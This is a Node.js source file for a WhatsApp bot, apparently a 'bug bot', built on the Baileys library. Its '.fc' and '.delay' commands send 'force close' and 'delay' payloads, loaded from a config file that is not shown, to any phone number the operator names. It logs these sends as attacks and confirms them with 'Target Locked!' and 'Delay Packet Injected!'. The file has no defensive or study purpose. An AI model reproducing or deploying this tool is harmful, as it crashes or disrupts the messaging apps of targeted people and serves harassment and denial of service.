const { 
    default: makeWASocket, 
    useMultiFileAuthState, 
    DisconnectReason, 
    fetchLatestBaileysVersion 
} = require("@whiskeysockets/baileys");
const pino = require("pino");
const { Boom } = require("@hapi/boom");
const config = require("./config");

async function startEngine() {
    const { state, saveCreds } = await useMultiFileAuthState(config.sessions);
    const { version } = await fetchLatestBaileysVersion();

    const client = makeWASocket({
        version,
        logger: pino({ level: "silent" }),
        printQRInTerminal: true,
        auth: state,
        browser: [config.name, "Chrome", "1.0.0"]
    });

    console.log(config.terminal.ready);

    client.ev.on("connection.update", (update) => {
        const { connection, lastDisconnect } = update;
        if (connection === "close") {
            let reason = new Boom(lastDisconnect?.error)?.output.statusCode;
            if (reason !== DisconnectReason.loggedOut) { startEngine(); }
        } else if (connection === "open") {
            console.log(config.terminal.connected);
        }
    });

    client.ev.on("creds.update", saveCreds);

    client.ev.on("messages.upsert", async (chatUpdate) => {
        try {
            const m = chatUpdate.messages[0];
            if (!m.message) return;
            const from = m.key.remoteJid;
            const text = m.message.conversation || m.message.extendedTextMessage?.text || "";

            // Logic Command
            if (text.startsWith(config.prefix)) {
                const command = text.slice(1).trim().split(/ +/).shift().toLowerCase();
                const args = text.trim().split(/ +/).slice(1);
                const target = args[0] + "@s.whatsapp.net";

                switch (command) {
                    case "fc": // Command .fc 628xxx
                        if (!args[0]) return client.sendMessage(from, { text: "Mana nomor targetnya, Fool?" });
                        console.log(`[ATTACK] Sending Force Close to: ${args[0]}`);
                        await client.sendMessage(target, { text: config.payloads.forceClose });
                        await client.sendMessage(from, { text: "Target Locked! Force Close Sent." });
                        break;

                    case "delay": // Command .delay 628xxx
                        if (!args[0]) return client.sendMessage(from, { text: "Nomor target, Bre!" });
                        await client.sendMessage(target, { text: config.payloads.delay });
                        await client.sendMessage(from, { text: "Delay Packet Injected!" });
                        break;
                        
                    case "status":
                        await client.sendMessage(from, { text: `${config.name} V${config.version} is Active.` });
                        break;
                }
            }
        } catch (err) {
            console.log("Error logic:", err);
        }
    });
}

startEngine();
